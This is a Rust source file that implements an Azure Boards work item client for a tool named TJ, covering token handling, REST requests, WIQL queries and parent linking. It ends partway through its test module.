//! Azure Boards work items through the Azure DevOps REST API.

/// The Azure DevOps Server collections a user approved to receive their Azure credential.
pub mod servers;

use std::{
    fmt, io,
    process::{Command, Stdio},
    sync::{Mutex, PoisonError},
    time::{Duration, Instant},
};

use base64::{Engine, engine::general_purpose::STANDARD};
use chrono::{DateTime, SecondsFormat, Utc};
use json_patch::{AddOperation, Patch, PatchOperation, TestOperation, jsonptr::PointerBuf};
use serde::{Deserialize, Serialize, de::DeserializeOwned};
use thiserror::Error;
use ureq::{
    Agent, Timeout,
    config::Config,
    http::{self, Method, StatusCode},
    tls::{RootCerts, TlsConfig},
};
use url::Url;

use self::servers::Server;
use crate::{
    command::ChildExt,
    domain::{
        item::{
            Created, Destination, Draft, FieldName,
            ports::{
                CheckError, FindError, LinkError, MarkedError, NotCreated, SendError, Tracker,
            },
        },
        tracker::{self, Collection, CollectionError, Provider, Reference, Selection},
    },
    excerpt::StrExt,
};

/// How errors name this tracker.
const TRACKER: &str = "Azure Boards";
const API_VERSION: &str = "api-version=7.1";
/// The longest `System.Title` Azure Boards accepts.
const TITLE_LIMIT: usize = 255;
/// The Microsoft Entra resource that identifies Azure DevOps.
const RESOURCE: &str = "499b84ac-1321-427f-aa17-267ca6975798";
const CHILD_TO_PARENT: &str = "System.LinkTypes.Hierarchy-Reverse";
const PATCH: &str = "application/json-patch+json";
const JSON: &str = "application/json";
/// Azure DevOps reads at most this many ids in one work item request.
const BATCH: usize = 200;
/// Longest the Azure CLI may take to issue a token.
const TOKEN_TIMEOUT: Duration = Duration::from_secs(30);
/// Longest TJ reuses a token the Azure CLI issued. The CLI renews a token with five minutes or
/// less left, so one it issued lasts at least this long, however long TJ waits between requests,
/// such as a review's passes between its check and its filing.
const TOKEN_REUSE: Duration = Duration::from_mins(4);

/// A field the destination requires, with the values it accepts.
#[derive(Debug, Clone, PartialEq, Eq, Hash)]
pub struct Field {
    /// The name callers supply, such as `attribution`.
    name: FieldName,
    /// The work item field it sets, such as `Custom.Attribution`.
    path: String,
    /// The accepted values; empty accepts any non-empty value.
    values: Vec<String>,
}

/// A declared field names no work item field.
#[derive(Debug, Error, PartialEq, Eq)]
#[error("field `{}` needs a `field` reference name", .0.as_str())]
pub struct PathError(FieldName);

impl Field {
    /// The field `name` callers supply, setting the work item field `path` to one of `values`, or
    /// to any non-empty value when `values` is empty.
    pub fn new(name: FieldName, path: String, values: Vec<String>) -> Result<Self, PathError> {
        if path.trim().is_empty() {
            return Err(PathError(name));
        }
        Ok(Self { name, path, values })
    }

    fn accepts(&self, value: &str) -> bool {
        !value.trim().is_empty()
            && (self.values.is_empty() || self.values.iter().any(|v| v == value))
    }

    fn usage(&self) -> String {
        let accepted = if self.values.is_empty() {
            "value".to_owned()
        } else {
            self.values.join("|")
        };
        format!("{}=<{accepted}>", self.name.as_str())
    }
}

/// Where and what to create.
#[derive(Debug, Clone, PartialEq, Eq, Hash)]
pub struct Settings {
    organization: String,
    project: String,
    work_item_type: String,
    area_path: Option<String>,
    fields: Vec<Field>,
    /// The organization's base address.
    collection: Collection,
    /// The tracker scope its work items are referenced in.
    selection: Selection,
}

impl Settings {
    /// Items of `work_item_type` in `project` of `organization`, filed under `area_path` (the
    /// project's default when unset) and carrying `fields`. `url` is the organization's base
    /// URL, `https://dev.azure.com/{organization}` when unset.
    pub fn new(
        organization: String,
        project: String,
        work_item_type: String,
        area_path: Option<String>,
        url: Option<String>,
        fields: Vec<Field>,
    ) -> Result<Self, SettingsError> {
        for (name, value) in [
            ("organization", &organization),
            ("project", &project),
            ("work item type", &work_item_type),
        ] {
            if value.trim().is_empty() {
                return Err(SettingsError::Empty(name));
            }
        }
        let cloud = Selection::new(
            Provider::AZURE_DEVOPS,
            &format!("dev.azure.com/{organization}"),
        )
        .map_err(|source| SettingsError::Organization {
            organization: organization.clone(),
            source,
        })?;
        let collection = match url {
            Some(url) => Collection::parse(&url).map_err(SettingsError::Url)?,
            None => Collection::parse(&format!("https://dev.azure.com/{organization}"))
                .map_err(SettingsError::Url)?,
        };
        let selection = if collection.is_cloud(&organization) {
            cloud
        } else {
            Selection::new(Provider::AZURE_DEVOPS, collection.url().as_str())
                .expect("a collection's URL is an Azure DevOps scope")
        };
        Ok(Self {
            organization,
            project,
            work_item_type,
            area_path: area_path.filter(|path| !path.trim().is_empty()),
            fields,
            collection,
            selection,
        })
    }

    /// The organization's base address. A server other than Azure DevOps Services must be
    /// `approved`, which is read only then.
    fn collection(
        &self,
        approved: impl FnOnce() -> Result<Vec<Server>, servers::ReadError>,
    ) -> Result<Collection, ServerError> {
        let collection = self.collection.clone();
        if collection.is_cloud(&self.organization) {
            return Ok(collection);
        }
        let server = Server::new(collection).map_err(ServerError::Unapprovable)?;
        if approved()
            .map_err(ServerError::Approvals)?
            .contains(&server)
        {
            Ok(server.into_collection())
        } else {
            Err(ServerError::Unapproved(server))
        }
    }
}

/// How requests are authorized.
#[derive(Clone, PartialEq, Eq, Hash)]
pub enum Credential {
    /// A personal access token, from `AZURE_DEVOPS_EXT_PAT`.
    Pat(String),
    /// A token the Azure CLI issues for the signed-in user.
    AzureCli,
}

impl fmt::Debug for Credential {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        match self {
            Self::Pat(_) => f.write_str("Pat(..)"),
            Self::AzureCli => f.write_str("AzureCli"),
        }
    }
}

/// The settings do not describe a destination.
#[derive(Debug, Error)]
pub enum SettingsError {
    /// A required setting is empty.
    #[error("the Azure DevOps {0} must not be empty")]
    Empty(&'static str),
    /// The organization cannot scope work item references.
    #[error("`{organization}` is not a valid Azure DevOps organization")]
    Organization {
        /// The rejected organization.
        organization: String,
        /// Why it cannot scope references.
        #[source]
        source: tracker::SelectionError,
    },
    /// The URL is not an organization's base address.
    #[error("the Azure DevOps URL is not an organization's base address")]
    Url(#[source] CollectionError),
}

/// The project's server cannot receive the Azure credential.
#[derive(Debug, Error)]
pub enum ServerError {
    /// The project selects a server the user has not approved to receive their credential.
    #[error(
        "{0} is not an approved Azure DevOps server; if you trust it with your Azure credential, run `tj item allow \"{0}\"` once"
    )]
    Unapproved(Server),
    /// The project selects a server no approval may name, such as one reached over plain http.
    #[error("the project's Azure DevOps server cannot be approved")]
    Unapprovable(#[source] servers::Unapprovable),
    /// The approved servers could not be read.
    #[error(transparent)]
    Approvals(servers::ReadError),
}

/// Azure Boards work items in one project, created as one work item type.
pub struct Boards {
    destination: Destination,
    base: Url,
    project: String,
    work_item_type: String,
    area_path: Option<String>,
    fields: Vec<Field>,
    credential: Credential,
    /// The Azure CLI's last token.
    token: Mutex<Option<Token>>,
    agent: Agent,
}

impl fmt::Debug for Boards {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.debug_struct("Boards")
            .field("destination", &self.destination)
            .field("base", &self.base.as_str())
            .finish_non_exhaustive()
    }
}

impl Boards {
    /// Prepare the client. A server other than Azure DevOps Services must be `approved`, which is
    /// read only then.
    pub fn new(
        settings: Settings,
        credential: Credential,
        approved: impl FnOnce() -> Result<Vec<Server>, servers::ReadError>,
    ) -> Result<Self, ServerError> {
        let base = settings.collection(approved)?.url().clone();
        let Settings {
            project,
            work_item_type,
            area_path,
            fields,
            selection,
            ..
        } = settings;
        let loopback = base.scheme() == "http";
        let mut config = Config::builder()
            .tls_config(
                TlsConfig::builder()
                    .root_certs(RootCerts::PlatformVerifier)
                    .build(),
            )
            .timeout_global(Some(Duration::from_mins(1)))
            .http_status_as_error(false)
            .max_redirects(0)
            .max_redirects_will_error(false);
        if loopback {
            config = config.proxy(None);
        }
        Ok(Self {
            destination: Destination::new(selection, &format!("{project}/{work_item_type}")),
            base,
            project,
            work_item_type,
            area_path,
            fields,
            credential,
            token: Mutex::new(None),
            agent: Agent::new_with_config(config.build()),
        })
    }

    fn reference(&self, id: u64) -> Result<Reference, tracker::ReferenceError> {
        Reference::new(
            Provider::AZURE_DEVOPS,
            self.destination.tracker().scope().as_str(),
            &id.to_string(),
        )
    }

    /// The states of the work item type in which a work item is finished: those in the
    /// `Completed` or `Removed` category, whatever a custom process names them.
    fn closed_states(&self) -> Result<Vec<String>, ReadError> {
        let url = self.endpoint(
            true,
            &[
                "_apis",
                "wit",
                "workitemtypes",
                &self.work_item_type,
                "states",
            ],
            API_VERSION,
        );
        let reply = self.get(&url).map_err(ReadError::Exchange)?;
        Ok(reply
            .read::<States>()
            .map_err(ReadError::Reply)?
            .value
            .into_iter()
            .filter(|state| matches!(state.category.as_str(), "Completed" | "Removed"))
            .map(|state| state.name)
            .collect())
    }

    /// The ids of the work items `wiql` selects, posted to `url`.
    fn query(&self, url: &Url, wiql: &Wiql) -> Result<Vec<u64>, ReadError> {
        let reply = self
            .call(Method::POST, url, Some((JSON, wiql)))
            .map_err(ReadError::Exchange)?;
        Ok(reply
            .read::<WorkItemQueryResult>()
            .map_err(ReadError::Reply)?
            .work_items
            .into_iter()
            .map(|entry| entry.id)
            .collect())
    }

    /// `{base}[/{project}]/{tail}?{query}`, with each segment percent-encoded.
    fn endpoint(&self, project: bool, tail: &[&str], query: &str) -> Url {
        let mut url = self.base.clone();
        {
            let mut path = url
                .path_segments_mut()
                .expect("the base URL was checked to be hierarchical");
            path.pop_if_empty();
            if project {
                path.push(&self.project);
            }
            path.extend(tail);
        }
        if !query.is_empty() {
            url.set_query(Some(query));
        }
        url
    }

    /// The address a person opens the item at.
    fn page(&self, id: u64) -> String {
        self.endpoint(true, &["_workitems", "edit", &id.to_string()], "")
            .into()
    }

    fn item(&self, id: u64, links: Option<&Links>) -> Result<Created, Unusable> {
        let url = links
            .and_then(|links| links.html.as_ref())
            .map_or_else(|| self.page(id), |link| link.href.clone());
        Ok(Created::new(
            self.reference(id).map_err(Unusable)?,
            Some(url),
        ))
    }

    /// Existing parent links must name the same collection as the new item's reference.
    fn points_at(&self, href: &str, id: &str) -> bool {
        let Ok(mut url) = Url::parse(href) else {
            return false;
        };
        let Some((collection_path, resource)) =
            url.path().trim_end_matches('/').rsplit_once("/_apis/")
        else {
            return false;
        };
        let Some((resource, found)) = resource.rsplit_once('/') else {
            return false;
        };
        if found != id || !resource.eq_ignore_ascii_case("wit/workitems") {
            return false;
        }
        let collection_path = collection_path.to_owned();
        url.set_query(None);
        url.set_fragment(None);
        // Azure may include a project after the collection in an API resource URL.
        for path in [
            Some(collection_path.as_str()),
            collection_path.rsplit_once('/').map(|(base, _)| base),
        ]
        .into_iter()
        .flatten()
        {
            url.set_path(path);
            if let Ok(candidate) = Collection::parse(url.as_str())
                && (candidate.url() == &self.base
                    || self
                        .destination
                        .tracker()
                        .scope()
                        .as_str()
                        .strip_prefix("dev.azure.com/")
                        .is_some_and(|organization| candidate.is_cloud(organization)))
            {
                return true;
            }
        }
        false
    }

    fn authorization(&self) -> Result<String, CliError> {
        match &self.credential {
            Credential::Pat(pat) => Ok(format!("Basic {}", STANDARD.encode(format!(":{pat}")))),
            Credential::AzureCli => {
                let mut cached = self.token.lock().unwrap_or_else(PoisonError::into_inner);
                let token = match cached
                    .take()
                    .filter(|token| token.is_reusable(Instant::now()))
                {
                    Some(token) => token,
                    None => Token::issue()?,
                };
                Ok(format!("Bearer {}", cached.insert(token).as_str()))
            }
        }
    }

    fn call<T: Serialize>(
        &self,
        method: Method,
        url: &Url,
        body: Option<(&str, &T)>,
    ) -> Result<Reply, Failure> {
        let authorization = self.authorization().map_err(Failure::Credential)?;
        let request = http::Request::builder()
            .method(method)
            .uri(url.as_str())
            .header("Authorization", authorization)
            .header("Accept", JSON);
        let response = match body {
            Some((content_type, body)) => self.agent.run(
                request
                    .header("Content-Type", content_type)
                    .body(serde_json::to_string(body).expect("a request body serializes"))
                    .map_err(Failure::Build)?,
            ),
            None => self.agent.run(request.body(()).map_err(Failure::Build)?),
        }
        .map_err(Failure::from_transport)?;
        let mut reply = Reply {
            status: response.status(),
            body: String::new(),
            location: response
                .headers()
                .get("location")
                .and_then(|value| value.to_str().ok())
                .map(str::to_owned),
        };
        match response.into_body().read_to_string() {
            Ok(text) => reply.body = text,
            Err(error) if reply.succeeded() => return Err(Failure::Body(error)),
            Err(_) => {}
        }
        Ok(reply)
    }

    fn get(&self, url: &Url) -> Result<Reply, Failure> {
        self.call::<()>(Method::GET, url, None)
    }

    /// The JSON Patch that creates the item: only caller- and project-supplied fields.
    fn creation(&self, draft: &Draft) -> Patch {
        let set = |field: &str, value: &str| {
            PatchOperation::Add(AddOperation {
                path: PointerBuf::from_tokens(["fields", field]),
                value: value.into(),
            })
        };
        let mut operations = vec![set("System.Title", draft.title().as_str())];
        if !draft.description().is_empty() {
            // Azure Boards stores a description as HTML. The draft keeps a carriage return
            // inside a line, which HTML would show as a space.
            let text = draft
                .description()
                .replace("\r\n", "\n")
                .replace('\r', "\n");
            let html = html_escape::encode_text(&text).replace('\n', "<br>");
            operations.push(set("System.Description", &html));
        }
        if let Some(area) = &self.area_path {
            operations.push(set("System.AreaPath", area));
        }
        for field in &self.fields {
            if let Some(value) = draft.fields().get(&field.name) {
                operations.push(set(&field.path, value));
            }
        }
        Patch(operations)
    }
}

impl Tracker for Boards {
    fn destination(&self) -> &Destination {
        &self.destination
    }

    fn check(&self, draft: &Draft) -> Result<(), CheckError> {
        let names: Vec<String> = draft
            .fields()
            .keys()
            .filter(|name| self.fields.iter().all(|field| field.name != **name))
            .map(|name| name.as_str().to_owned())
            .collect();
        if !names.is_empty() {
            return Err(CheckError::Undeclared {
                tracker: TRACKER,
                names,
            });
        }
        let usage: Vec<String> = self
            .fields
            .iter()
            .filter(|field| {
                draft
                    .fields()
                    .get(&field.name)
                    .is_none_or(|value| !field.accepts(value))
            })
            .map(Field::usage)
            .collect();
        if !usage.is_empty() {
            return Err(CheckError::Missing {
                tracker: TRACKER,
                usage,
            });
        }
        if draft.title().as_str().chars().count() > TITLE_LIMIT {
            return Err(CheckError::TitleLength {
                tracker: TRACKER,
                limit: TITLE_LIMIT,
            });
        }
        let refused = |parent: &Reference| CheckError::Parent {
            tracker: TRACKER,
            parent: parent.clone(),
        };
        if let Some(parent) = draft.parent()
            && !self.destination.tracker().contains(parent)
        {
            return Err(refused(parent));
        }
        // The credential is obtained before anything is recorded, so a slow or signed-out Azure
        // CLI never holds the item lock or delays an attempt.
        self.authorization()
            .map_err(|error| CheckError::Credential {
                tracker: TRACKER,
                source: error.into(),
            })?;
        let Some(parent) = draft.parent() else {
            return Ok(());
        };
        // A mistyped parent would otherwise surface only after the work item exists.
        let url = self.endpoint(
            false,
            &["_apis", "wit", "workitems", parent.native_id().as_str()],
            &format!("fields=System.Id&{API_VERSION}"),
        );
        let unconfirmed = |source| CheckError::Unconfirmed {
            tracker: TRACKER,
            source,
        };
        let reply = self.get(&url).map_err(|error| unconfirmed(error.into()))?;
        if reply.succeeded() {
            Ok(())
        } else if reply.status == StatusCode::NOT_FOUND {
            Err(refused(parent))
        } else {
            Err(unconfirmed(reply.rejection().into()))
        }
    }

    fn create(&self, draft: &Draft) -> Result<Created, SendError> {
        let url = self.endpoint(
            true,
            &[
                "_apis",
                "wit",
                "workitems",
                &format!("${}", self.work_item_type),
            ],
            API_VERSION,
        );
        let reply = self
            .call(Method::POST, &url, Some((PATCH, &self.creation(draft))))
            .map_err(Failure::into_send)?;
        if reply.status != StatusCode::OK {
            return Err(reply.rejection().into_send());
        }
        // The work item exists, but this reply does not say which it is.
        let lost = |source| SendError::Unknown {
            tracker: TRACKER,
            source,
        };
        let made: Made = reply.json().map_err(|error| lost(error.into()))?;
        self.item(made.id, made.links.as_ref())
            .map_err(|error| lost(error.into()))
    }

    fn find(&self, draft: &Draft, since: DateTime<Utc>) -> Result<Vec<Created>, FindError> {
        let failed = |source| FindError {
            tracker: TRACKER,
            source,
        };
        let url = self.endpoint(
            true,
            &["_apis", "wit", "wiql"],
            &format!("{API_VERSION}&timePrecision=true"),
        );
        let wiql = Wiql::created(&self.work_item_type, draft, since);
        let ids = self
            .query(&url, &wiql)
            .map_err(|error| failed(error.into()))?;
        let mut found = Vec::new();
        for chunk in ids.chunks(BATCH) {
            let list: Vec<String> = chunk.iter().map(ToString::to_string).collect();
            let url = self.endpoint(
                false,
                &["_apis", "wit", "workitems"],
                &format!("ids={}&fields=System.Title&{API_VERSION}", list.join(",")),
            );
            let reply = self.get(&url).map_err(|error| failed(error.into()))?;
            for work in reply
                .read::<Fetched>()
                .map_err(|error| failed(error.into()))?
                .value
            {
                let same = work
                    .fields
                    .as_ref()
                    .and_then(|fields| fields.title.as_deref())
                    == Some(draft.title().as_str());
                if same {
                    found.push(
                        self.item(work.id, work.links.as_ref())
                            .map_err(|error| failed(error.into()))?,
                    );
                }
            }
        }
        Ok(found)
    }

    fn open_marked(&self, marker: &str) -> Result<Vec<Created>, MarkedError> {
        let failed = |source| MarkedError {
            tracker: TRACKER,
            source,
        };
        let closed = self.closed_states().map_err(|error| failed(error.into()))?;
        let url = self.endpoint(true, &["_apis", "wit", "wiql"], API_VERSION);
        let ids = self
            .query(&url, &Wiql::marked(&self.work_item_type, marker, &closed))
            .map_err(|error| failed(error.into()))?;
        ids.iter()
            .map(|&id| self.item(id, None).map_err(|error| failed(error.into())))
            .collect()
    }

    fn link_parent(&self, item: &Reference, parent: &Reference) -> Result<(), LinkError> {
        let failed = |source| LinkError {
            tracker: TRACKER,
            source,
        };
        let selection = self.destination.tracker();
        if !selection.contains(item) || !selection.contains(parent) {
            return Err(failed(Conflict::Outside.into()));
        }
        let id = item.native_id().as_str();
        let item_url = self.endpoint(
            false,
            &["_apis", "wit", "workitems", id],
            &format!("$expand=relations&{API_VERSION}"),
        );
        let reply = self.get(&item_url).map_err(|error| failed(error.into()))?;
        let current: Linked = reply.read().map_err(|error| failed(error.into()))?;
        let parents: Vec<&Relation> = current
            .relations
            .iter()
            .flatten()
            .filter(|relation| relation.rel == CHILD_TO_PARENT)
            .collect();
        let wanted = parent.native_id().as_str();
        if parents
            .iter()
            .any(|relation| self.points_at(&relation.url, wanted))
        {
            return Ok(());
        }
        if !parents.is_empty() {
            return Err(failed(Conflict::Reparent.into()));
        }
        let relation = Relation {
            rel: CHILD_TO_PARENT.to_owned(),
            url: format!(
                "{}/_apis/wit/workItems/{wanted}",
                self.base.as_str().trim_end_matches('/')
            ),
        };
        // The test makes Azure DevOps refuse the patch if the item changed since it was read.
        let patch = Patch(vec![
            PatchOperation::Test(TestOperation {
                path: PointerBuf::from_tokens(["rev"]),
                value: current.rev.into(),
            }),
            PatchOperation::Add(AddOperation {
                path: PointerBuf::from_tokens(["relations", "-"]),
                value: serde_json::to_value(relation).expect("a relation serializes"),
            }),
        ]);
        let url = self.endpoint(false, &["_apis", "wit", "workitems", id], API_VERSION);
        let reply = self
            .call(Method::PATCH, &url, Some((PATCH, &patch)))
            .map_err(|error| failed(error.into()))?;
        if reply.succeeded() {
            Ok(())
        } else {
            Err(failed(reply.rejection().into()))
        }
    }
}

/// The Azure CLI could not issue a token.
#[derive(Debug, Error)]
enum CliError {
    /// Neither `az` nor `az.cmd` is installed.
    #[error("neither AZURE_DEVOPS_EXT_PAT nor the Azure CLI (`az`) is available")]
    Missing,
    /// The CLI could not be started or waited for.
    #[error("could not run the Azure CLI")]
    Run(#[source] io::Error),
    /// The CLI did not finish in time and was stopped.
    #[error("the Azure CLI issued no token within {} seconds", TOKEN_TIMEOUT.as_secs())]
    Late,
    /// The CLI failed, such as when no one is signed in.
    #[error("the Azure CLI could not issue a token: {0}")]
    Refused(String),
    /// The CLI succeeded without printing a token.
    #[error("the Azure CLI returned no token")]
    Empty,
}

/// A bearer token the Azure CLI issued for the signed-in user. It is a secret, so its `Debug`
/// output omits it.
#[derive(Clone, PartialEq, Eq, Hash)]
struct Token {
    secret: String,
    issued: Instant,
}

impl fmt::Debug for Token {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.write_str("Token(..)")
    }
}

impl Token {
    /// Whether the token may be sent again at `now`.
    fn is_reusable(&self, now: Instant) -> bool {
        now.duration_since(self.issued) < TOKEN_REUSE
    }

    /// Ask the Azure CLI for a token. It is read from the CLI's output, never passed on a command
    /// line, and the CLI is stopped after [`TOKEN_TIMEOUT`].
    fn issue() -> Result<Self, CliError> {
        for program in ["az", "az.cmd"] {
            // std runs `az.cmd` through cmd.exe with Windows' batch-file quoting rules.
            let mut child = match Command::new(program)
                .args([
                    "account",
                    "get-access-token",
                    "--resource",
                    RESOURCE,
                    "--query",
                    "accessToken",
                    "-o",
                    "tsv",
                ])
                .stdin(Stdio::null())
                .stdout(Stdio::piped())
                .stderr(Stdio::piped())
                .spawn()
            {
                Ok(child) => child,
                Err(error) if error.kind() == io::ErrorKind::NotFound => continue,
                Err(error) => return Err(CliError::Run(error)),
            };
            let output = child
                .output_within(TOKEN_TIMEOUT)
                .map_err(CliError::Run)?
                .ok_or(CliError::Late)?;
            if !output.status.success() {
                return Err(CliError::Refused(
                    String::from_utf8_lossy(&output.stderr).brief(),
                ));
            }
            let secret = String::from_utf8_lossy(&output.stdout).trim().to_owned();
            if secret.is_empty() {
                return Err(CliError::Empty);
            }
            return Ok(Self {
                secret,
                issued: Instant::now(),
            });
        }
        Err(CliError::Missing)
    }

    fn as_str(&self) -> &str {
        &self.secret
    }
}

/// An HTTP exchange that brought back no reply.
#[derive(Debug, Error)]
enum Failure {
    /// No credential could be obtained, so nothing was sent.
    #[error("no Azure DevOps credential is available")]
    Credential(#[source] CliError),
    /// The request could not be built, so nothing was sent.
    #[error("the request could not be built")]
    Build(#[source] ureq::http::Error),
    /// The transport failed before it could have sent the request.
    #[error("could not connect")]
    Connect(#[source] ureq::Error),
    /// The exchange failed after the request may have been sent.
    #[error("the exchange was interrupted")]
    Exchange(#[source] ureq::Error),
    /// A successful reply's body could not be read.
    #[error("the reply body could not be read")]
    Body(#[source] ureq::Error),
}

impl Failure {
    /// Whether the request may have reached Azure DevOps.
    fn sent(&self) -> bool {
        matches!(self, Self::Exchange(_) | Self::Body(_))
    }

    fn into_send(self) -> SendError {
        if self.sent() {
            SendError::Unknown {
                tracker: TRACKER,
                source: self.into(),
            }
        } else {
            SendError::NotCreated(NotCreated::Unsent {
                tracker: TRACKER,
                source: self.into(),
            })
        }
    }
}

impl Failure {
    /// Classify a transport failure by whether it could have followed a written request.
    /// ureq reports a refused or unreachable connect as an I/O error, and an established
    /// connection can fail with the same unreachable kinds after the request went out, so only
    /// a refusal, which TCP gives only while connecting, proves that nothing was sent.
    fn from_transport(error: ureq::Error) -> Self {
        use ureq::Error;
        let before_sending = match &error {
            Error::HostNotFound
            | Error::ConnectionFailed
            | Error::BadUri(_)
            | Error::Http(_)
            | Error::InvalidProxyUrl
            | Error::Tls(_)
            | Error::Rustls(_)
            | Error::Pem(_)
            | Error::Timeout(Timeout::Resolve | Timeout::Connect) => true,
            Error::Io(error) => {
                let text = error.to_string();
                error.kind() == io::ErrorKind::ConnectionRefused
                    || text.contains("invalid peer certificate")
                    || text.contains("peer is incompatible")
            }
            _ => false,
        };
        if before_sending {
            Self::Connect(error)
        } else {
            Self::Exchange(error)
        }
    }
}

/// What Azure DevOps answered to one request: its status, body and redirect target.
struct Reply {
    status: StatusCode,
    body: String,
    location: Option<String>,
}

impl Reply {
    /// Whether Azure DevOps did what was asked. It answers an unaccepted credential with its
    /// sign-in page and `203 Non-Authoritative Information`.
    fn succeeded(&self) -> bool {
        self.status.is_success() && self.status != StatusCode::NON_AUTHORITATIVE_INFORMATION
    }

    /// What Azure DevOps said went wrong.
    fn rejection(&self) -> Rejection {
        Rejection {
            status: self.status,
            said: serde_json::from_str::<Problem>(&self.body)
                .ok()
                .and_then(|problem| problem.message)
                .map(|text| text.brief())
                .filter(|text| !text.is_empty()),
            redirected: self.location.is_some(),
        }
    }

    fn json<T: DeserializeOwned>(&self) -> Result<T, Malformed> {
        serde_json::from_str(&self.body).map_err(Malformed)
    }

    /// What the request asked to read.
    fn read<T: DeserializeOwned>(&self) -> Result<T, ReplyError> {
        if self.succeeded() {
            self.json().map_err(ReplyError::Malformed)
        } else {
            Err(ReplyError::Rejected(self.rejection()))
        }
    }
}

/// Azure DevOps could not be read.
#[derive(Debug, Error)]
enum ReadError {
    /// The exchange brought back no reply.
    #[error(transparent)]
    Exchange(Failure),
    /// The reply did not hold what was asked for.
    #[error(transparent)]
    Reply(ReplyError),
}

/// A reply did not hold what was asked for.
#[derive(Debug, Error)]
enum ReplyError {
    /// Azure DevOps did not do what was asked.
    #[error(transparent)]
    Rejected(Rejection),
    /// The reply was not in the documented form.
    #[error(transparent)]
    Malformed(Malformed),
}

/// Azure DevOps did not do what was asked.
#[derive(Debug, Error)]
struct Rejection {
    status: StatusCode,
    /// Its own explanation.
    said: Option<String>,
    /// Whether it answered with a redirect.
    redirected: bool,
}

impl fmt::Display for Rejection {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        if self.status == StatusCode::NON_AUTHORITATIVE_INFORMATION {
            return f.write_str(
                "the credential was not accepted (Azure DevOps answered with its sign-in page)",
            );
        }
        write!(
            f,
            "HTTP {} {}",
            self.status.as_u16(),
            self.status
                .canonical_reason()
                .unwrap_or("unexpected status")
        )?;
        match &self.said {
            Some(text) => write!(f, ": {text}"),
            None if self.redirected && self.status.is_redirection() => {
                f.write_str(": redirected away from the API")
            }
            None => Ok(()),
        }
    }
}

impl Rejection {
    /// Classify a create reply that did not return the documented work item receipt.
    fn into_send(self) -> SendError {
        let tracker = TRACKER;
        match self.status.as_u16() {
            203 | 401 | 403 => SendError::NotCreated(NotCreated::Denied {
                tracker,
                source: self.into(),
            }),
            400..=499 if self.status != StatusCode::REQUEST_TIMEOUT => {
                SendError::NotCreated(NotCreated::Refused {
                    tracker,
                    source: self.into(),
                })
            }
            _ => SendError::Unknown {
                tracker,
                source: self.into(),
            },
        }
    }
}

/// A reply was not in the documented form.
#[derive(Debug, Error)]
#[error("the reply was not in the expected form")]
struct Malformed(#[source] serde_json::Error);

/// A reply named a work item id no reference can hold.
#[derive(Debug, Error)]
#[error("the reply named an unusable work item id")]
struct Unusable(#[source] tracker::ReferenceError);

/// The parent link cannot be made as asked.
#[derive(Debug, Error)]
enum Conflict {
    /// One of the items is in another organization.
    #[error("both items must be in this Azure DevOps organization")]
    Outside,
    /// The item already has another parent, which this link would replace.
    #[error("the item already has a different parent")]
    Reparent,
}

/// A Work Item Query Language query, the body Azure DevOps' WIQL endpoint takes.
#[derive(Debug, PartialEq, Eq, Serialize)]
struct Wiql {
    query: String,
}

impl Wiql {
    /// The work items of `work_item_type` the signed-in user created whose description holds
    /// `marker`, in none of the `closed` states.
    fn marked(work_item_type: &str, marker: &str, closed: &[String]) -> Self {
        let open = if closed.is_empty() {
            String::new()
        } else {
            let names: Vec<String> = closed.iter().map(|name| Self::literal(name)).collect();
            format!(" AND [System.State] NOT IN ({})", names.join(", "))
        };
        Self {
            query: format!(
                "SELECT [System.Id] FROM WorkItems WHERE [System.TeamProject] = @project \
                 AND [System.WorkItemType] = {} AND [System.Description] CONTAINS WORDS {}{open} \
                 AND [System.CreatedBy] = @Me",
                Self::literal(work_item_type),
                Self::literal(marker)
            ),
        }
    }

    /// The work items of `work_item_type` titled as `draft` that the signed-in user created at or
    /// after `since`.
    fn created(work_item_type: &str, draft: &Draft, since: DateTime<Utc>) -> Self {
        Self {
            query: format!(
                "SELECT [System.Id] FROM WorkItems WHERE [System.TeamProject] = @project \
                 AND [System.WorkItemType] = {} AND [System.Title] = {} \
                 AND [System.CreatedDate] >= {} AND [System.CreatedBy] = @Me",
                Self::literal(work_item_type),
                Self::literal(draft.title().as_str()),
                Self::literal(&since.to_rfc3339_opts(SecondsFormat::Secs, true))
            ),
        }
    }

    /// `text` as a quoted WIQL string.
    fn literal(text: &str) -> String {
        format!("'{}'", text.replace('\'', "''"))
    }
}

#[derive(Deserialize)]
struct Problem {
    message: Option<String>,
}

#[derive(Deserialize)]
struct Links {
    html: Option<Link>,
}

#[derive(Deserialize)]
struct Link {
    href: String,
}

#[derive(Deserialize)]
struct Made {
    id: u64,
    #[serde(rename = "_links")]
    links: Option<Links>,
}

/// A work item type's states, as Azure DevOps returns them.
#[derive(Deserialize)]
struct States {
    value: Vec<State>,
}

/// One state, and the category, such as `Completed`, that says what it means.
#[derive(Deserialize)]
struct State {
    name: String,
    category: String,
}

/// The work items a WIQL query matched.
#[derive(Deserialize)]
struct WorkItemQueryResult {
    #[serde(rename = "workItems")]
    work_items: Vec<WorkItemReference>,
}

#[derive(Deserialize)]
struct WorkItemReference {
    id: u64,
}

#[derive(Deserialize)]
struct Fetched {
    value: Vec<Work>,
}

#[derive(Deserialize)]
struct Work {
    id: u64,
    fields: Option<Titled>,
    #[serde(rename = "_links")]
    links: Option<Links>,
}

#[derive(Deserialize)]
struct Titled {
    #[serde(rename = "System.Title")]
    title: Option<String>,
}

#[derive(Deserialize)]
struct Linked {
    rev: u64,
    relations: Option<Vec<Relation>>,
}

/// A link from a work item to another.
#[derive(Serialize, Deserialize)]
struct Relation {
    rel: String,
    url: String,
}

#[cfg(test)]
mod tests {
    use super::*;

    fn name(text: &str) -> FieldName {
        FieldName::parse(text).unwrap()
    }

    fn attribution() -> Field {
        Field {
            name: name("attribution"),
            path: "Custom.Attribution".to_owned(),
            values: vec!["TechOps".to_owned(), "Platform".to_owned()],
        }
    }

    fn settings_at(url: Option<&str>) -> Result<Settings, SettingsError> {
        Settings::new(
            "Contoso".to_owned(),
            "Web App".to_owned(),
            "Product Backlog Item".to_owned(),
            Some("Web App\\Ops".to_owned()),
            url.map(str::to_owned),
            vec![attribution()],
        )
    }

    fn settings() -> Settings {
        settings_at(None).unwrap()
    }

    fn boards() -> Boards {
        Boards::new(settings(), Credential::Pat("secret".to_owned()), || {
